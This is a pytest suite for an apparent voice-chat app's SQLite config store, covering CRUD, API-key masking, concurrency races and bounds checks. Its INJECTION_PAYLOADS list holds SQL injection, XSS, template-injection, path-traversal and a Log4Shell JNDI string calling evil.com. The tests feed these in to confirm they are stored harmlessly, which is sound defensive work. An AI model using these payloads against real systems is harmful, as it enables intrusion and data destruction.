"""SQLite config store: CRUD, secret masking/retention, injection, concurrency and boundary defense."""

import os
import asyncio
import random
import sqlite3
import tempfile
import pydantic
import pytest
import aiosqlite

from galgame2voice.database.session import get_db, init_db
from galgame2voice.database.crud import (
    mask_api_key, is_masked_key,
    get_settings, get_settings_raw, update_settings, verify_console_token,
    list_providers, get_provider, get_provider_raw, get_active_provider,
    create_provider, update_provider, set_active_provider, delete_provider,
    list_voice_profiles, get_voice_profile, get_active_voice_profile,
    create_voice_profile, update_voice_profile, set_active_voice_profile, delete_voice_profile,
    get_or_create_session, get_session, delete_session, clear_session_messages,
    add_message, get_recent_messages, count_session_messages
)
from galgame2voice.database.models import (
    SettingsUpdate, ProviderCreate, ProviderUpdate, VoiceProfileCreate, VoiceProfileUpdate, MessageCreate
)


@pytest.mark.parametrize(
    ("secret", "masked"),
    [("", ""), ("short", "********"), ("12345678", "********"), ("sk-123456789", "sk-****6789")],
)
def test_mask_secret_edge_cases(secret, masked):
    assert mask_api_key(secret) == masked


async def test_voice_profile_unique_name_constraint(temp_db_path, sample_voice_profile):
    insert = ("INSERT INTO voice_profiles (name, gpt_weights_path, sovits_weights_path, ref_audio_path, prompt_text) "
              "VALUES (?, ?, ?, ?, ?)")
    async with aiosqlite.connect(temp_db_path) as db:
        await db.execute(insert, (sample_voice_profile["name"], "w.ckpt", "w.pth", "r.wav", "text"))
        await db.commit()
        with pytest.raises(sqlite3.IntegrityError):
            await db.execute(insert, (sample_voice_profile["name"], "w2.ckpt", "w2.pth", "r2.wav", "text2"))
            await db.commit()


@pytest.fixture
async def db_file():
    with tempfile.NamedTemporaryFile(suffix=".db", delete=False) as f:
        path = f.name
    await init_db(path)
    yield path
    if os.path.exists(path):
        os.remove(path)


async def test_settings_update_with_key_retention(db_file):
    """update_settings keeps the stored secret when the masked string is submitted back."""
    secret = "sec-console-secret-token-1234567890"
    async with get_db(db_file) as conn:
        await update_settings(conn, SettingsUpdate(console_token=secret))
        assert (await get_settings_raw(conn)).console_token == secret
        masked_resp = await get_settings(conn, mask=True)
        assert is_masked_key(masked_resp.console_token)
        await update_settings(conn, SettingsUpdate(speed_factor=1.25, console_token=masked_resp.console_token))
        raw2 = await get_settings_raw(conn)
        assert raw2.speed_factor == 1.25
        assert raw2.console_token == secret
        assert await verify_console_token(conn, raw2.console_token) is True
        assert await verify_console_token(conn, "wrong-token") is False


async def test_provider_crud_operations(db_file):
    async with get_db(db_file) as conn:
        new_p = await create_provider(conn, ProviderCreate(
            id="my_llm", name="My Custom LLM", api_base_url="https://api.myllm.com/v1",
            api_key="sk-secret1234567890abcdef", chat_model="my-model-v1", is_active=False,
        ))
        assert new_p.id == "my_llm"
        assert new_p.api_key == "sk-****cdef"
        await set_active_provider(conn, "my_llm")
        assert (await get_active_provider(conn)).id == "my_llm"
        # Updating the model with the masked key keeps the stored key.
        await update_provider(conn, "my_llm", ProviderUpdate(chat_model="my-model-v2", api_key="sk-****cdef"))
        raw_p = await get_provider_raw(conn, "my_llm")
        assert raw_p.chat_model == "my-model-v2"
        assert raw_p.api_key == "sk-secret1234567890abcdef"
        assert await delete_provider(conn, "my_llm") is True
        assert await get_provider(conn, "my_llm") is None


async def test_voice_profile_crud_operations(db_file):
    async with get_db(db_file) as conn:
        created = await create_voice_profile(conn, VoiceProfileCreate(
            name="Test Girl", description="A test character", gpt_weights_path="weights/test.ckpt",
            sovits_weights_path="weights/test.pth", ref_audio_path="ref/test.wav", prompt_text="テストテキストです",
            prompt_lang="ja", text_lang="ja", system_prompt="You are Test Girl",
        ))
        assert created.id == 1  # First user-created voice in a fresh DB.
        assert created.name == "Test Girl"
        assert await set_active_voice_profile(conn, created.id) is True
        assert (await get_active_voice_profile(conn)).id == created.id
        updated = await update_voice_profile(conn, created.id, VoiceProfileUpdate(description="Updated desc"))
        assert updated.description == "Updated desc"
        assert await delete_voice_profile(conn, created.id) is True
        assert await get_voice_profile(conn, created.id) is None


async def test_session_and_message_history(db_file):
    session_id = "web-sess-001"
    async with get_db(db_file) as conn:
        assert (await get_or_create_session(conn, session_id, channel="web")).id == session_id
        for i in range(15):
            await add_message(conn, MessageCreate(
                session_id=session_id, role="user" if i % 2 == 0 else "assistant",
                content_chinese=f"对话_{i}", content_japanese=f"対話_{i}", latency_ms=100 + i,
            ))
        assert await count_session_messages(conn, session_id) == 15
        recent = await get_recent_messages(conn, session_id, limit=10)
        assert len(recent) == 10
        assert recent[0].content_chinese == "对话_5"  # chronological sliding window
        assert recent[-1].content_chinese == "对话_14"
        assert await clear_session_messages(conn, session_id) is True
        assert await count_session_messages(conn, session_id) == 0
        assert await delete_session(conn, session_id) is True
        assert await get_session(conn, session_id) is None


@pytest.fixture
async def adversarial_db(tmp_path):
    path = str(tmp_path / "adversarial.db")
    await init_db(path)
    async with get_db(path) as conn:
        await create_voice_profile(conn, VoiceProfileCreate(
            name="Test voice", gpt_weights_path="test.ckpt", sovits_weights_path="test.pth", is_default=True,
        ))
    yield path
    try:
        os.remove(path)
    except OSError:
        pass


async def test_high_concurrency_interleaved_crud(adversarial_db):
    """40 concurrent workers interleave reads and writes across settings, providers, voices, sessions, messages."""
    async def worker_task(worker_id: int):
        async with get_db(adversarial_db) as conn:
            for i in range(10):
                op = (worker_id + i) % 5
                if op == 0:
                    await update_settings(conn, SettingsUpdate(
                        speed_factor=round(0.5 + (random.random() * 2.0), 2), temperature=round(random.random(), 2),
                    ))
                elif op == 1:
                    sess_id = f"worker-sess-{worker_id}-{i}"
                    await get_or_create_session(conn, sess_id)
                    await add_message(conn, MessageCreate(
                        session_id=sess_id, role="user" if i % 2 == 0 else "assistant",
                        content_chinese=f"并发测试消息_{worker_id}_{i}",
                        content_japanese=f"並行テストメッセージ_{worker_id}_{i}",
                        latency_ms=random.randint(50, 500),
                    ))
                elif op == 2:
                    assert await get_active_provider(conn) is not None
                    assert (await get_settings(conn)).active_provider_id is not None
                elif op == 3:
                    msgs = await get_recent_messages(conn, f"worker-sess-{worker_id}-{max(0, i-1)}", limit=5)
                    assert isinstance(msgs, list)
                elif op == 4:
                    assert len(await list_voice_profiles(conn)) >= 1

    results = await asyncio.gather(*[worker_task(w) for w in range(40)], return_exceptions=True)
    for idx, res in enumerate(results):
        if isinstance(res, Exception):
            pytest.fail(f"Worker {idx} failed with exception: {res}")
    async with get_db(adversarial_db) as conn:
        assert await get_settings(conn) is not None
        assert len(await list_providers(conn)) == 10


async def test_concurrent_session_creation_race(adversarial_db):
    """25 concurrent get_or_create_session calls for the same id create exactly one session."""
    target_session_id = "shared-race-session-999"

    async def create_task():
        async with get_db(adversarial_db) as conn:
            return await get_or_create_session(conn, target_session_id, channel="web")

    results = await asyncio.gather(*[create_task() for _ in range(25)], return_exceptions=True)
    exceptions = [res for res in results if isinstance(res, Exception)]
    if exceptions:
        pytest.fail(f"Concurrent get_or_create_session failed with {len(exceptions)} exceptions: {exceptions[0]}")
    for res in results:
        assert res.id == target_session_id
    async with get_db(adversarial_db) as conn:
        async with conn.execute("SELECT COUNT(*) FROM sessions WHERE id = ?", (target_session_id,)) as cursor:
            assert (await cursor.fetchone())[0] == 1


async def test_concurrent_init_db_race():
    fd, path = tempfile.mkstemp(suffix=".db", prefix="adv_init_race_")
    os.close(fd)
    os.remove(path)
    try:
        results = await asyncio.gather(*[init_db(path) for _ in range(10)], return_exceptions=True)
        exceptions = [res for res in results if isinstance(res, Exception)]
        if exceptions:
            pytest.fail(f"Concurrent init_db failed with exception: {exceptions[0]}")
        async with get_db(path) as conn:
            assert await list_voice_profiles(conn) == []  # First install awaits user voice setup.
            assert len(await list_providers(conn)) == 10
    finally:
        if os.path.exists(path):
            os.remove(path)


INJECTION_PAYLOADS = [
    "'; DROP TABLE settings; --",
    "' OR '1'='1' --",
    "admin'--",
    "\" OR \"\"=\"",
    "<script>alert('xss')</script>",
    "{{7*7}}",
    "${jndi:ldap://evil.com/a}",
    "\x00\x01\x02\x03\x04\x05\x06\x07\x08",
    "👾👽🤖🧙‍♂️🌸💥🔥🌟",
    "SELECT * FROM providers WHERE 'a'='a';",
    "../../../etc/passwd",
    "\\" * 50,
    " " * 100,
    "A" * 10000,
]


async def test_sql_injection_in_session_and_messages(adversarial_db):
    async with get_db(adversarial_db) as conn:
        for idx, payload in enumerate(INJECTION_PAYLOADS):
            sess_id = f"sess_{idx}_{payload[:20]}"
            sess = await get_or_create_session(conn, session_id=sess_id, channel="web", user_id=payload[:30])
            assert sess.id == sess_id
            msg = await add_message(conn, MessageCreate(
                session_id=sess_id, role="user", content_chinese=payload, content_japanese=payload,
                audio_url=f"/audio/{payload[:10]}.wav", latency_ms=100,
            ))
            assert msg.content_chinese == payload
            fetched_msgs = await get_recent_messages(conn, sess_id, limit=5)
            assert len(fetched_msgs) >= 1
            assert fetched_msgs[-1].content_chinese == payload
        async with conn.execute("SELECT COUNT(*) FROM settings;") as cursor:
            assert (await cursor.fetchone())[0] == 1


async def test_sql_injection_in_provider_crud(adversarial_db):
    async with get_db(adversarial_db) as conn:
        for idx, payload in enumerate(INJECTION_PAYLOADS):
            provider_id = f"adv_prov_{idx}"
            created = await create_provider(conn, ProviderCreate(
                id=provider_id, name=payload[:50], api_base_url=f"https://api.example.com/{payload[:10]}",
                api_key=f"sk-secret_{payload[:20]}", chat_model=payload[:30], custom_headers={"X-Custom": payload[:50]},
            ))
            assert created.id == provider_id
            raw_p = await get_provider_raw(conn, provider_id)
            assert raw_p is not None
            assert raw_p.custom_headers == {"X-Custom": payload[:50]}
            assert await delete_provider(conn, provider_id) is True


async def test_set_active_provider_non_existent(adversarial_db):
    async with get_db(adversarial_db) as conn:
        assert await get_active_provider(conn) is not None
        await set_active_provider(conn, "non_existent_provider_id_999")
        assert await get_active_provider(conn) is not None, "set_active_provider with invalid ID broke active provider state!"


async def test_settings_update_out_of_bounds_validation(adversarial_db):
    """An out-of-range speed_factor must not be persisted and brick get_settings()."""
    async with get_db(adversarial_db) as conn:
        try:
            await update_settings(conn, SettingsUpdate(speed_factor=50.0))
        except (pydantic.ValidationError, ValueError):
            pass
        settings = await get_settings(conn)
        assert settings.speed_factor <= 3.0, "DB persisted out-of-bounds speed_factor!"
